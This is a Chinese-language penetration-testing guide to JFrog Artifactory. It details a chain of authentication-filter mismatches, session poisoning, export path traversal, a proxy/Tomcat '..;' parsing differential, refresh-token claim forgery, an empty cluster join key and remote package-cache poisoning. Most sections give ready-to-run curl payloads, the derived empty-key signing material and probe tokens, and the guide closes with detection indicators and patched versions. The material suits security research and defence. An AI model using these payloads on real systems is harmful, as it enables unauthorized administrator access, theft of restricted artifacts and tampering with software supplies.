---
attack_surface: [认证/授权绕过, 协议解析差异, 供应链/依赖]
impact: [权限提升, 身份伪造, 机密性破坏, 完整性破坏, 远程代码执行, 信息泄露]
risk_level: 严重
prerequisites:
  - JWT 三段式结构与 HS256 签名，iss / scp / kid 声明的含义
  - Spring Security 过滤器链与 JAX-RS 资源路由的匹配差异
  - 制品库 remote repository 与 -cache 仓库模型、内容寻址存储
  - 能保留原始请求路径的 HTTP 客户端（curl --path-as-is）
difficulty: 高级
related_techniques:
  - jwt-claim-trust
  - path-traversal
  - session-poisoning
  - artifact-cache-poisoning
  - cluster-join-key
tools:
  - curl
  - JWT 编解码与签名工具
  - sha256sum
---

# Artifactory Hacking Guide — 认证过滤器错配、令牌铸造与包缓存投毒

> 关联文档：[JWT](../../User%20input/Structured%20objects/JWT/README.md) · [IDOR / BOLA](../../Other%20Helpful%20Vulnerabilities/IDOR/README.md) · [File Inclusion / Path Traversal](../../User%20input/Reflected%20Values/File%20Inclusion-Path%20Traversal/README.md) · [Proxy & WAF Protections Bypass](../../Proxies/Proxy%20%26%20WAF%20Protections%20Bypass/README.md) · [Tomcat](../../Web%20Servers%20%26%20Middleware/Tomcat/README.md)

---

# 0x01 原理与分类

## 1.0 TL;DR

- **这是什么**：Artifactory 是 JFrog 的制品库，一次请求通常落在两个进程上——Artifactory 主体（`/artifactory/api/...`、`/artifactory/ui/...`）与 Access 身份服务（`/access/api/v1/...`）；本文的缺陷集中在「身份如何被铸造」与「制品如何被读取」两层。
- **攻击链怎么走**：未认证请求先借过滤器与资源路由的匹配差异铸出匿名 JWT，再用 stash 助手把 JWT 升级成携带受限制品的元数据的有状态会话，接着把内容寻址的 blob 导出到 Tomcat 静态根，最后用反向代理与 Tomcat 的路径解析差分按时间戳回取；旁的链是 refresh claim 先于验签、空 join key 伪造集群节点，以及仓库管理员面的远程缓存投毒。
- **本文特有的名词**：匿名主体（`anonymous`，`users` 角色）、stash（已废弃的 UI 助手）、`jf-router`（Artifactory 前置路由）、内容寻址存储（按 SHA-1/SHA-256 取 blob）、join key（集群加入的共享密钥）、refresh token（换取新 access token 的凭据）。

## 1.1 攻击面

这条链按数据流分层，每一层都假设上一层已经完成 ACL 判断，于是判定被推给了一个不会出错的假设。攻击面因此不在一处，而在层与层的交接处。

| 层 | 端点 / 组件 | 判定失效 |
|---|---|---|
| 安全过滤器链 | `/access/api/v1/aws/token` 与尾斜杠变体 | 过滤器匹配器与 JAX-RS 路由不一致，跳过 AWS 头与 IAM 身份校验 |
| UI 助手 | `/artifactory/ui/stashResults` | 水合对象时不查仓库读权限；bearer 请求被建立会话 |
| 文件系统导出 | `/artifactory/ui/stashResults/export` | 未校验的 stash 名被拼进子目录，`../` 逃逸 |
| 反向代理 | `jf-router` / Traefik → Tomcat `localhost:8081` | 前端与 Tomcat 对同一原始路径的解析不同 |
| 令牌端点 | `/artifactory/api/security/token`（refresh） | claim 先于签名验证被信任 |
| 集群加入 | `/access/api/v1/registry/join`（常见于 8082） | 空 join key 可预测，未认证请求可伪造节点 |
| 仓库管理面 | `repositories` 配置 API 与 `-cache` 仓库 | upstream 可改指、缓存可删，同名同版本被替换 |

## 1.2 分类依据

按触发机制归类，不按载荷形式。0x03–0x06 是**同一条链**的四步，不能当成四个独立漏洞来读：0x03–0x05 是核心三步；0x06 只在需要经 jf-router 回取时加入，8081 直连可省。CVE-2026-42018 与 CVE-2026-69107 是这条链的两个记录号，报告的四个缺陷里，CVE-2026-42018 对应第 1 步（匿名 JWT 铸造），CVE-2026-69107 覆盖第 2–4 步（无 ACL 水合、导出遍历、路由解析混淆），并非一步一个编号。

| 根因 | 承载小节 | 判定对象 |
|---|---|---|
| 协议解析差异 | 0x03 尾斜杠、0x06 路由差分 | 同一路径被过滤器/资源、前端/Tomcat 判成两件事 |
| 认证/授权绕过 | 0x04 无 ACL 水合、0x05 导出、0x07 refresh、0x09 join | 身份或对象授权被跳过 |
| 供应链/依赖 | 0x08 远程缓存投毒 | 同名同版本的字节被替换 |

0x05 的二级组件遍历形式上是一条路径注入，但其结果是绕过仓库 ACL：受保护对象被复制到不需要认证的 Tomcat 静态根。因此本文把它归在认证/授权绕过的结果里，而不是单独开一个注入类。

# 0x02 检测 / 前置条件

## 2.1 侦察与指纹

Artifactory 的公开面容易确认，难的是确认「跑的是哪个版本、哪个进程暴露在哪个端口」。端点、默认值和缓解措施随时间变过，每个技术点都要按部署版本复核。测试的常见起点是匿名访问与仓库权限，再按部署版本核对已知漏洞，最后看后利用路径；本专题聚焦与身份铸造、制品读取直接相关的端点。

| 观察点 | 能确认什么 | 备注 |
|---|---|---|
| `/artifactory/api/system/version` | 版本号 | 需要 token；0x03 的验证请求就用了这个端点 |
| `/artifactory/ui/stashResults` | stash UI 助手是否存在 | 该特性已被标记为废弃，新版本上可能不再暴露 |
| `/access/api/v1/registry/join` | Access 路由上的集群加入端点 | 常见于 8082 端口 |
| `jf-router` 或前置 Traefik 的响应头与路由行为 | 是否存在反向代理层 | `/artifactory/` 前缀匹配可能被路径技巧绕过 |
| 8081 是否直连可达 | 能否省去路由差分的 `..;` 步骤 | 可达时可直接向 Tomcat 请求静态路径 |

这些观察点对应 0x03–0x09 用到的端点与拓扑；指纹成立不等于漏洞成立，版本与启用状态仍需逐项确认。

匿名访问基线：以未认证客户端请求一个已知的 UI/API 路径，记录状态码与跳转；再用 0x03 铸出的 token 重放同一路径，比较响应差异。仓库权限基线：用低权账号与匿名身份请求同一制品路径，比较 200/403/404 与响应体；这组对照是 0x04 枚举 oracle 与 0x05 导出绕过的判定前提（基于机制推导的通用基线）。

## 2.2 前置条件与限制

| 链 | 需要 | 不需要 | 备注 |
|---|---|---|---|
| 0x03 匿名 JWT | 受影响版本的 AWS token-exchange 过滤器；`anonymous` 主体存在 | 任何账号 | AWS token exchange 是否启用需按部署确认（基于机制推导） |
| 0x04 stash 水合 | stash 特性可用；一个有效 bearer JWT | 管理员权限 | 已废弃，默认可用性未给出（基于机制推导） |
| 0x05 导出 | 已投毒的会话；可写的导出基目录；时间戳可猜 | 仓库读权限 | 完整 JSON schema 未给出，其他 flag 可能必需 |
| 0x06 路由差分 | `jf-router`/Traefik 拓扑；代理原样转发原始路径 | 8081 直连时可跳过 | 只给典型部署，代理版本清单未给出 |
| 0x07 refresh 越权 | 低权限用户的有效可刷新 token；自管版 < 7.146.27 | 管理员凭据 | 仅自管版，云环境未展开 |
| 0x08 缓存投毒 | 仓库管理员面（改 upstream、删 `-cache`） | 公开/私有源优先级差异 | 功能级滥用，不依赖版本漏洞 |
| 0x09 cluster join | 8082 可达；`additional-join-keys` 未设置或为空；脆弱 Access 构建 | 任何用户身份 | 8082 对外暴露是默认还是配置需按部署确认（基于机制推导） |

以下四处前提缺少明确条件——AWS token exchange 的启用、stash 的默认可用性、8082 的暴露、导出端点的完整 schema——本文只按已写机制补保守判断，并在正文标注「基于机制推导」；这些不是公告结论，部署时须逐项核实。

# 0x03 尾斜杠安全过滤器错配

这是「未认证请求 → 任意受限制品读取」链的第一处错配。链的推进方式是沿身份走：安全过滤器链 → UI 助手 → 会话对象 → 内容寻址存储 → 文件系统导出 → 反向代理；CVE-2026-42018 对应这一处过滤器错配（第 1 步）；CVE-2026-69107 覆盖后续第 2–4 步（无 ACL 水合、导出遍历、路由解析混淆），两个编号并非一步一个。

## 3.1 尾斜杠安全过滤器错配

### 3.1.1 机制

在受影响版本里，AWS token-exchange 认证过滤器精确匹配 `POST /api/v1/aws/token`，而 JAX-RS 资源同时接受 `/api/v1/aws/token/`。多出的尾斜杠让 Spring 的 `AntPathRequestMatcher` 返回 false，于是 `OncePerRequestFilter.shouldNotFilter()` 直接跳过 AWS 头与 IAM 身份的校验，**但请求照样到达 token 处理器**。

过滤器被跳过后，Spring 的回退匿名过滤器填充了空的安全上下文。token 资源带 `@SkipAuthorization`，只读取上下文里的用户名，就在没有证据表明 AWS 认证建立过该身份的情况下铸造了一个 JWT。Artifactory 的匿名主体是 `users` 角色里的一个数据库用户，所以返回的 `applied-permissions/user` token 能满足由 `@RolesAllowed({"admin", "user"})` 保护的端点——**即使普通的匿名访问已经被关闭**。

### 3.1.2 怎么用（payload 原样）

先确认尾斜杠把过滤器跳过了：

```bash
curl -sS -X POST \
  'https://artifactory/access/api/v1/aws/token/' \
  -H 'Content-Type: application/json' \
  -d '{}'
```

拿到 token 后打一个受 `user` 角色保护的端点验证：

```bash
JWT='<access_token>'
curl -sS 'https://artifactory/artifactory/api/system/version' \
  -H "Authorization: Bearer ${JWT}"
```

### 3.1.3 条件与失败场景

- 只对「过滤器与资源路由器使用**不同匹配器**」的实现成立。凡是命中这类结构，就把路径变体全测一遍：尾斜杠、重复分隔符、编码后的分隔符、点段（dot segment）、路径参数。
- AWS token exchange 必须在该部署中启用（基于机制推导）；过滤器只在对应功能存在时进入这条链，默认启用状态需按部署确认。
- 匿名主体必须存在且属于 `users` 角色；普通匿名访问关闭不影响这条链，因为过滤器跳过的是认证，不是授权。
- 失败场景（基于机制推导）：资源路由器不接受该路径变体时返回 404/405；过滤器未被跳过时，请求因缺少 AWS 头或 IAM 身份而失败；返回的 token 若不含 `user` 角色，后续端点返回 403。
- 这比登录框绕过的面更宽：**任何信任通用 `SecurityContext` 主体的凭据铸造端点都要审**。判定要求不是「存在某个回退身份」，而是「能证明预期机制认证过这个主体」。登录绕过家族的通用手法见 [Login Bypass](../../User%20input/Bypasses/Login%20Bypass/README.md)；403/401 状态码层的绕过专题（待建）。

# 0x04 无 ACL 对象水合与会话投毒

## 4.1 无 ACL 对象水合与会话投毒

### 4.1.1 机制

已废弃的 stash 特性在 `POST /artifactory/ui/stashResults` 接受搜索模型。对 `quick` 类型的结果，攻击者可控的 `repoKey` 与 `relativePath` 会被拼成 `RepoPath`；随后 `RepositoryServiceImpl.getItemInfo()` 返回一个 `FileInfo`——带 SHA-1/SHA-256、大小、时间戳和仓库元数据，**却不检查调用方是否有权读那个逻辑路径**。存在与不存在的制品路径还会产生可区分的响应，形成一个仓库/制品枚举 oracle。

同一条流程还会对「只有 bearer 的请求」调用 `request.getSession(true)`，并把水合出的对象存在攻击者可控的 `name` 下。结果是：**bearer JWT 被升级成了一个有状态会话，里面装着对一个本来读不到的制品的特权元数据。**

这个形态值得在搜索、剪贴板、批处理、导出、备份、复制、恢复这些助手接口上逐一测试：接受一个标识、在内部构造出可信对象，就可能整体跳过对象级授权层。

### 4.1.2 怎么用（payload 原样）

```bash
STASH='../opt/jfrog/artifactory/app/artifactory/tomcat/webapps/ROOT/markertag'

curl -sk --path-as-is -D headers.txt -c cookies.txt -X POST \
  "https://artifactory/artifactory/ui/stashResults?name=${STASH}" \
  -H "Authorization: Bearer ${JWT}" \
  -H 'Content-Type: application/json' \
  -H 'X-Requested-With: artUI' \
  -d '[{"type":"quick","repoKey":"sample-repo","relativePath":"builds/sample/sample-v1.0.0"}]'
```

成功的响应会设置 `SESSION` cookie，并把受限制品的 `FileInfo` 绑定到那个带遍历形态的 stash 键上。后续导出请求要同时保留 JWT 与 cookie。

### 4.1.3 条件与失败场景

- stash 特性必须存在并可用（基于机制推导）：该特性已被标记为废弃，默认可用性、弃用时间与版本范围没有明确口径；新版本上该 UI 助手可能已不暴露。
- 需要先有一个有效 bearer JWT（可来自 0x03，也可来自其他铸造路径）；原文的请求示例带 `X-Requested-With: artUI`，但该头是否强制未说明，按部署验证。
- 枚举 oracle 依赖「存在 / 不存在」响应可区分；两类响应的实际状态码或报错文本没有固定口径，判定时要先做存在与不存在两组的对照。
- 水合成功不一定等于会话可复用：要确认响应确实下发 `SESSION` cookie，且后续导出请求同时携带 JWT 与 cookie。
- 失败场景（基于机制推导）：stash 被移除返回 404；加固版本在 `getItemInfo()` 里补了读权限检查；会话未建立导致导出为空；若目标部署校验 `X-Requested-With`，缺少该头也可能失败。
- 这是 [IDOR/BOLA](../../Other%20Helpful%20Vulnerabilities/IDOR/README.md) 的一个应用特化实例，差别在于被引用的对象是服务端元数据，而不是一条带数字 ID 的记录。

# 0x05 内容寻址导出与二级组件遍历

## 5.1 内容寻址导出与二级组件遍历

### 5.1.1 机制

Artifactory 的导出路径用 `getBinary(sourceFile.getSha1(), headers)` 解引用被 stash 的对象，**在读取 blob 之前不再复核任何仓库 ACL**。在一个内容寻址的系统里，持有一个有效 digest 或元数据对象，就可能等价于读权限——只要低层导出/恢复代码把 digest 当成充分的授权凭据。

导出端点校验了 JSON body 里的路径，但随后用**未校验的 stash 名**加时间戳构造子目录：

```java
String baseExportName = searchResults.getName() + "-" + timestamp;
File tmpExportDir = new File(validatedBaseDir, baseExportName);
```

只校验 `validatedBaseDir` 是不够的。以 `../` 开头的 stash 名在字符串拼接后依然存在，`FileUtils.forceMkdir()` 在创建最终父目录时把它解析掉了。正确做法是：**在每个攻击者可控组件都拼接完之后，对完整目标路径做规范化，再验证它仍位于导出根之下。** 路径拼接与规范化校验的通用原理见 [File Inclusion and Path Traversal](../../User%20input/Reflected%20Values/File%20Inclusion-Path%20Traversal/README.md)。

### 5.1.2 怎么用（payload 原样）

与安全相关的导出字段就是那个带遍历形态的 `name`、一个被允许的基目录（如 `/tmp`），以及装着被投毒 stash 对象的会话。**部署的端点 schema 还可能要求其他 JSON 标志**：

```bash
curl -sk --path-as-is -D export-headers.txt -b cookies.txt -X POST \
  "https://artifactory/artifactory/ui/stashResults/export?name=${STASH}" \
  -H "Authorization: Bearer ${JWT}" \
  -H 'Content-Type: application/json' \
  -H 'X-Requested-With: artUI' \
  -d '{"path":"/tmp"}'
```

在示例 stash 名下，受限制的 blob 会被复制到 Tomcat 未认证静态根下，目录名为 `markertag-yyyyMMdd.HHmmss`（`markertag` 只是示例，不是固定名）。HTTP 响应的 `Date` 头给出了时间戳搜索的上界；原始研究实测，测响应那一秒以及它前面两秒就够了。

这一步的意义在于：**把受保护对象导出到一个不受保护的 web 根，即使那个有漏洞的 API 从不直接返回字节，逻辑上的仓库 ACL 也被绕过了。**

### 5.1.3 条件与失败场景

- 导出端点的完整 JSON schema 未给出；其他 flag 可能为部署所必需。缺字段的报错本身就是一次 schema 探测机会（基于机制推导）。
- 时间戳目录按服务器本地时间生成，具体时区与精度未说明（基于机制推导）；`Date` 头只给出响应时刻，跨时区部署要先对齐服务器时钟再推断。
- 三秒窗口（响应秒 + 前两秒）是原始研究的实测结论；窗口内未命中不等于导出失败，可能是时间戳偏差或目录生成晚于响应（基于机制推导）。
- 导出基目录必须是服务端允许的路径（示例为 `/tmp`）；不允许时请求会被拒绝。
- 如果会话里没有对应的 stash 对象，或源工件路径不存在，导出在读 blob 前就会失败。
- 如果攻击者还能控制源制品的内容与文件名，这就变成一个**受约束的任意文件写原语**。但不要在没有单独交代下列前提的情况下声称 RCE：强制存在的时间戳父目录、保留的源文件名、扩展名、以及权限。原始研究展示的这条链只把这个写能力用于外泄。

# 0x06 jf-router 与 Tomcat 路径解析差分

## 6.1 jf-router 与 Tomcat 路径解析差分

### 6.1.1 机制

在典型部署里，`jf-router`/Traefik 暴露形如 `^/artifactory/(.*)$` 的路由并转发到 `localhost:8081` 上的 Tomcat。前端匹配并原样转发 `/artifactory/..;/...`，而 Tomcat 剥掉分号路径参数后得到一个 `..` 段，随即归一化进了自己的根 web 应用。**于是同一个 URL 既选中了后端路由，又逃出了 `/artifactory` 上下文。**

### 6.1.2 怎么用（payload 原样）

必须用一个保留原始路径的客户端——curl 在发送前会自己把点段归一化掉：

```bash
curl -si --path-as-is \
  'https://artifactory/artifactory/..;/index.html'
```

在存在漏洞的路由上，返回的是 Tomcat 根应用的 `index.html`，而不是 Artifactory 上下文里的资源。导出之后，再用同一个差分去请求候选的时间戳目录：

```bash
TAG='markertag'
for TS in 20260713.112308 20260713.112307 20260713.112306; do
  code=$(curl -sk --path-as-is -o /tmp/artifact -w '%{http_code}' \
    "https://artifactory/artifactory/..;/${TAG}-${TS}/sample-v1.0.0")
  [ "$code" = 200 ] && sha256sum /tmp/artifact && break
done
```

### 6.1.3 条件与失败场景

- 现有材料只给「典型部署」，没有给受影响的代理/网关版本与配置清单；`jf-router`/Traefik 这条拓扑成立与否要按现场确认。
- 前端必须原样转发原始路径。代理先做点段归一化、拒绝分号参数或拦截 `..` 时，请求会返回 400/403/404，差分不成立。
- 当 8081 端口可直连时，`..;` 这一步路由技巧就不需要了，可以直接向 Tomcat 请求那个时间戳静态路径——**这是前提，不是通例**。
- 换到其他技术栈时，要在每一跳上比较原始路径与归一化路径，并测试分号参数、尾斜杠、重复分隔符、编码分隔符与混合编码的每一种组合。
- 逐跳比较的方法论见 [Proxy & WAF Protections Bypass](../../Proxies/Proxy%20%26%20WAF%20Protections%20Bypass/README.md)；Tomcat 侧 `/..;/` 的解析根因见 [Tomcat — §3.4.1 `/..;/` 遍历](../../Web%20Servers%20%26%20Middleware/Tomcat/README.md#341--遍历)。

# 0x07 refresh-token claim 先于验签

## 7.1 refresh-token claim 先于签名验证

### 7.1.1 机制

refresh 端点必须在**使用**客户端提交的 access token 的 issuer 或 scope 去铸造替身之前，先**验证**它。在受影响的自管版 Artifactory 里（低于 7.146.27，CVE-2026-65616），一个持有有效可刷新 token 的低权限用户能改掉配套的 access-token JWT：把 `iss` 里的 `/users/` 后缀去掉，把 `scp` 设成 `applied-permissions/admin`，签名随便填。把这个伪造的 access token 连同**原来那个有效的 refresh token** 一起提交到 `POST /artifactory/api/security/token`，就可能拿到一个正确签名的管理员 token。

这是 refresh 流程的失败，**不是通用的 `alg=none` 接受，也不是直接的服务器 shell**——两者要分开说，否则会把一条越权链误读成签名校验完全缺失。签名与声明测试的通用手法见 [JWT](../../User%20input/Structured%20objects/JWT/README.md)。

### 7.1.2 怎么用（payload 原样）

在授权复现中，保留原始 JWT 头和 refresh secret，只改 payload 与签名，然后比较刷新所得 token 的 scope 与原用户的 scope。`JFROG_ORIGIN` 设为 scheme 加 host、不带 `/artifactory`。关键的输入组合是：

```bash
curl -sS -X POST "$JFROG_ORIGIN/artifactory/api/security/token" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'grant_type=refresh_token' \
  --data-urlencode "refresh_token=$VALID_REFRESH_TOKEN" \
  --data-urlencode "access_token=$FORGED_ACCESS_TOKEN"
```

伪造时改动的是 access-token JWT 的 payload：`iss` 去掉 `/users/` 后缀，`scp` 改为 `applied-permissions/admin`，签名用任意值；JWT header 保持原始结构。完整的 header/payload 示例未给出（这里列出的字段基于机制推导，不是可直接粘贴的 token）。

### 7.1.3 条件与失败场景

- 仅影响自管版、且版本低于 7.146.27；托管云环境未展开，不能按同一区间推断。
- 需要一个低权限用户的有效可刷新 token；refresh token 过期、撤销或不支持刷新时，请求在进入 claim 信任路径前就失败。
- 修复版本为 7.146.27（CVE-2026-65616）；官方公告只列这一条修复版本，若部署在其他分支，需按对应分支公告核对。
- 补丁行为：在做 issuer 与非管理员 scope 校验之前先检查签名，并对过期 token 保留一个显式例外。**仅仅解析 JWT 并不等于认证了它的声明**：claims 在被验证之前是攻击者可控的数据。
- 失败场景：修补后的端点会拒绝签名不匹配的 access token（过期 token 例外）、拒绝非管理员 scope、拒绝 issuer 与 refresh token 不匹配的组合。

# 0x08 远程包缓存投毒（需仓库管理员面）

## 8.1 用仓库管理面替换同名同版本

### 8.1.1 机制

一个 Artifactory 管理员可以重配某个 remote repository 的 upstream URL，并删掉它 `-cache` 仓库里的条目。若攻击者控制了这层管理面，两者组合就能在**同名同版本**下替换掉一个被信任的包，完全不需要依赖公开/私有注册表的优先级差异。

判定顺序是可执行的：

1. 找出一个在授权范围内、会被某个消费者（CI 或开发者机器）安装的包。
2. 把它的 remote repository 指向一个受控的、协议兼容的注册表。
3. 删掉缓存的包元数据**与** tarball。
4. 通过 remote repository 请求这两者，把缓存重新填充。

对 npm 来说，替换后的元数据必须写明替换 tarball 的名称与哈希。

**这与依赖混淆不同**：依赖混淆发生在解析器选中了不同的源或不同的版本，而这里源和版本都没变，变的是那些字节。

### 8.1.2 怎么用

用 Artifactory 有文档的 `GET /artifactory/api/repositories/{repoKey}` 与 `POST /artifactory/api/repositories/{repoKey}` 配置 API，不要假设 UI 内部路由是稳定的。删除缓存条目走 `/artifactory/{repoKey}-cache/{filePath}`；请求 `/artifactory/{repoKey}/{filePath}` 在缓存未命中时会触发一次上游请求。

仓库配置 API 的请求体示例未给出，实际字段以部署版本的 API 文档为准；判定时先读当前仓库配置，再改 upstream，最后按上面的顺序删缓存与回源。

### 8.1.3 条件与失败场景

- 需要仓库管理员面：能改 remote repository 的 upstream，能删除 `-cache` 条目。缺少任一能力，替换不成立。
- **只清元数据不会删掉不可变的 tarball**，而上游超时还可能返回陈旧元数据。所以在声称替换成功之前，要同时核对两个缓存对象**和**客户端实际解析到的 tarball。
- 执行边界是消费者上的**下一次全新安装**，不是 Artifactory 管理员的那次请求。对 npm，恶意包的 `postinstall` 钩子会在 `npm install` 或 `npm ci` 期间运行，除非生命周期脚本被禁用。
- 已存在的锁文件可能固定了原 tarball URL 与 integrity 哈希；**只改注册表元数据无法让那次安装接受另一个 tarball**。缓存中的本地安装、或一个没有变化的消费者，也都不会执行到替换品。
- 结论要写清楚：**管理员权限本身并不能证明能在另一个节点上执行代码。**
- 与依赖混淆的分界是「替换同一个名字同一个版本的字节」，不是「让解析器选到另一个源」；依赖混淆专题（待建）另述对比。

# 0x09 空值 join key 与 cluster-join JWT（CVE-2026-82329）

把**空白密钥值当作攻击者已知的密钥**，而不是「配置写错了」。在有漏洞的 JFrog Access 构建中，未设置的 `additional-join-keys` 解析为 `""`；代码只检查结果包装器是否存在、把返回的字符串切分、并且只校验十六进制语法。**空字符串在这个纯格式检查下是合法的，于是它被注册成了一个集群 join key。** 由此得到的密钥材料是确定性的：

```text
kid        = SHA-256("")
           = e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855
HS256 key  = PKCS#7-pad(hex_decode(""), 32)
           = 32 bytes of 0x20
```

这个模式比 Artifactory 一个产品更宽，审的时候盯三类代码：一是区分「查找成功」与「值非空白」的密钥加载器；二是会保留空白元素的列表解析；三是只强制编码合法、不强制最小熵或长度的校验器。**空/非空不变量要在两个位置都强制**：遍历已配置密钥之前，以及密钥对象的构造函数内部。

## 9.1 cluster-join 信任枢轴

### 9.1.1 机制

`POST /access/api/v1/registry/join` 是刻意免认证的——加入的节点还没有用户身份。它接受 `text/plain` 正文里的裸 JWT，通常经 Access 路由的 8082 端口进来。所以，用上面那个可预测密钥签出的 HS256 token，带 `iat`、`kid`、`service_id`、`node_id`、`skip_node_registration` 这些声明，就足以进入节点注册的信任路径。

一个有漏洞的默认安装会返回 HTTP 201，以及一个 `scp: admin` 且**没有 `exp` 声明**的 Access token。注意这第一份凭据的 audience 限制在 Access 上，真正的枢轴是后半段：用它铸造 token 的能力去请求一个 `applied-permissions/admin`、audience 为 `*@*` 的 token，后者才会被 Artifactory 的管理 API 接受。审 bootstrap、enrollment、服务注册类端点时，不要只看它最初签出的 scope，而要看它授权的**每一个 token 交换操作**——一个看起来只服务本机的凭据，可能可以被换成平台级的。

### 9.1.2 怎么用（payload 原样）

```http
POST /access/api/v1/registry/join HTTP/1.1
Host: artifactory.example.com:8082
Content-Type: text/plain

<HS256 JWT signed with 32 bytes of 0x20>
```

可用的声明集合是 `iat`、`kid`、`service_id`、`node_id`、`skip_node_registration`；`kid` 取 `SHA-256("")` 的十六进制值，签名密钥取上面的 32 字节 `0x20`。完整的、可直接使用的 JWT 未给出，这里只按 claim 集合与密钥推导列出构造要素（基于机制推导）。

### 9.1.3 条件与失败场景

- 需要目标 Access 构建存在空 join key 注册缺陷：`additional-join-keys` 未设置，或其解析结果中包含空白元素；已设置为单个非空值且解析不保留空元素的部署不走这条路径。
- 8082 必须可达（基于机制推导）：该端点通常经 Access 路由的 8082 端口进入，对外暴露的默认条件没有明确口径；主路由是否也转发该端点要按现场确认。
- 成功标志：HTTP 201、`scp: admin`、无 `exp` 的 Access token。失败场景：4xx、无 token、签名不匹配，或返回的 token 不能用于后续交换。
- 第一份 token 的 audience 限制在 Access，不能直接打 Artifactory 管理 API；必须继续找可交换的目标 audience `*@*` 的平台级 token。只拿到第一份 token 不等于拿到平台管理员。
- 无 `exp` 的 admin token 不会自然过期（基于机制推导）；升级后应轮换并核查其使用记录，而不是升级完就收工。

## 9.2 非侵入式密钥存在性指纹

### 9.2.1 机制

因为密钥查找发生在签名校验之前，所以两个故意无效的 JWT 就能测出空密钥是否已注册，而**不必真的铸出一个管理员 token**。探针用空字符串 `kid`，对照用一个未注册的诱饵 `kid`；两者使用同一个无效签名和固定 payload，因此既不需要签名材料也不需要时钟同步。

### 9.2.2 怎么用（payload 原样）

```bash
TARGET='https://artifactory.example.com:8082/access/api/v1/registry/join'
TOK_EMPTY='eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpYXQiOjIwMDAwMDAwMDAsImtpZCI6ImUzYjBjNDQyOThmYzFjMTQ5YWZiZjRjODk5NmZiOTI0MjdhZTQxZTQ2NDliOTM0Y2E0OTU5OTFiNzg1MmI4NTUiLCJzZXJ2aWNlX2lkIjoiamZydEAwMXByb2JlIiwibm9kZV9pZCI6InByb2JlIiwic2tpcF9ub2RlX3JlZ2lzdHJhdGlvbiI6dHJ1ZX0.aW52YWxpZA'
TOK_DECOY='eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpYXQiOjIwMDAwMDAwMDAsImtpZCI6ImJkZWI5YmEyMmFmOGZhNzNlNTlmZTdjNGQzYzQ4YWUxMTY1NjE3ZGQ3NmM3MjA3NzNjZGY2Y2JjMzNhOTFkZDciLCJzZXJ2aWNlX2lkIjoiamZydEAwMXByb2JlIiwibm9kZV9pZCI6InByb2JlIiwic2tpcF9ub2RlX3JlZ2lzdHJhdGlvbiI6dHJ1ZX0.aW52YWxpZA'
for token in "$TOK_EMPTY" "$TOK_DECOY"; do
  curl -sk -X POST "$TARGET" -H 'Content-Type: text/plain' -d "$token" |
    grep -E 'message|detail'
done
```

### 9.2.3 条件与失败场景

判读必须**成对**看，读单个响应没有意义：

| Empty-key probe | Decoy control | Interpretation |
| --- | --- | --- |
| Signature mismatch | Unknown `kid` | Empty key is registered; vulnerable |
| Unknown `kid` | Unknown `kid` | Empty key is not registered |
| Signature mismatch | Signature mismatch | Inconclusive; some Access builds try the main join key for every unknown `kid` |

三行的读法是：

- **第一行**——空 `kid` 得到「签名不匹配」（说明查找命中了某个 key、只是签名不对），诱饵 `kid` 得到「未知 `kid`」（查找没命中）。两者不同，说明空串确实被登记为 join key，**存在漏洞**。
- **第二行**——两个 `kid` 都被当成未知，说明空 key 没被登记，不成立。
- **第三行**——两边都返回签名不匹配，说明**这台主机对任何未知 `kid` 都回落去试主 join key**，于是这个指纹法本身失效，结论是 `Inconclusive`（不可判定），需要换别的证据。

补充限制：

- 两类错误的实际响应字符串或状态码没有固定口径；脚本只从 `message` / `detail` 字段取信息，字段名与措辞随版本可能不同。
- 哪些 Access 构建会对未知 `kid` 回落主 join key，版本范围没有给出；遇到第三行时，判据要从「查找是否命中」换成直接核对 Access 启动日志里的 join key 登记记录（见 A.1），而不是继续在响应差异上做文章。
- 超时、空响应或被网关拦截的响应都不能算作「unregistered / mismatch」中的任何一类，必须排除后再按成对结果解释。

# 0x0A 检测、加固与工具

## A.1 检测

针对受限制品外泄链，六个高信号点：

- `POST /access/api/v1/aws/token/` 带尾斜杠，尤其是紧接着出现匿名用户 JWT 活动；
- 描述为 `Generated access token for Aws assumed role token exchange` 的 `anonymous` token；
- 带 bearer 认证、同时又创建/使用 `SESSION` cookie 的 `/artifactory/ui/stashResults` 与 `/stashResults/export` 请求；
- 含 `../`、安装路径或 `tomcat/webapps/ROOT` 的 stash 名；
- Tomcat 根应用下出现意料之外的 `name-yyyyMMdd.HHmmss` 目录；
- 含 `/artifactory/..;/` 的原始 URL，尤其是跨相邻时间戳的重复请求。

针对 cluster-join 绕过，要把这些放到一起看：Access 启动日志里含 `Adding join key with kid: e3b0c442...` 的告警、`/access/api/v1/registry/join` 意料之外的 HTTP 201 响应、无过期时间的 `admin` scope token、陌生的管理员账号、以及 custom data 里含 `artifactory_admin` 的账号。

以下两类检测按已写机制补充（基于机制推导）：

- **refresh 越权**：`POST /artifactory/api/security/token` 的 `grant_type=refresh_token` 请求同时携带 `access_token` 时，若该 access token 的签名无法用任何已登记密钥验证、或其 `iss` 与 refresh token 所属用户不一致，而响应又返回 `applied-permissions/admin` scope，即为高信号；结合版本是否低于 7.146.27 判断。
- **远程缓存投毒**：remote repository 的 upstream URL 发生变更、`-cache` 仓库条目被删除、随后同一路径的元数据与 tarball 被重新拉取，这三件事在时间上相邻出现时，核对变更单与上游注册表主机是否属于受控来源。

## A.2 加固

- **升级到修复版本。** CVE-2026-82329 在 7.111.21、7.117.28、7.125.20、7.133.29、7.146.38、7.161.20 修复；托管 Cloud 环境由 JFrog 修复。补丁在构造 key 对象之前拒绝空白列表元素，并在 key 构造函数里拒绝 null 或空白值。CVE-2026-42018 在 7.111.20、7.117.27、7.125.19、7.133.28、7.146.8 修复（对应各维护分支）；CVE-2026-69107 在 7.104.16、7.111.14、7.117.21、7.125.14、7.133.21、7.146.8 修复（对应各维护分支）。CVE-2026-65616（refresh 签名越权）在 7.146.27 修复。
- **阻断后端端口与内部管理端点。** 阻止对后端端口（如 Tomcat 8081）与内部路由管理端点的直接外部访问；检查 Tomcat web 根与访问日志里 A.1 的指标。
- **升级后轮换。** 轮换 join key、Access token、目录/代理/邮件凭据，以及管理员能取到的上游注册表凭据。确认被删掉的可疑账号确实不能再认证——因为在缓存窗口期内 Artifactory 可能继续接受 basic 认证。
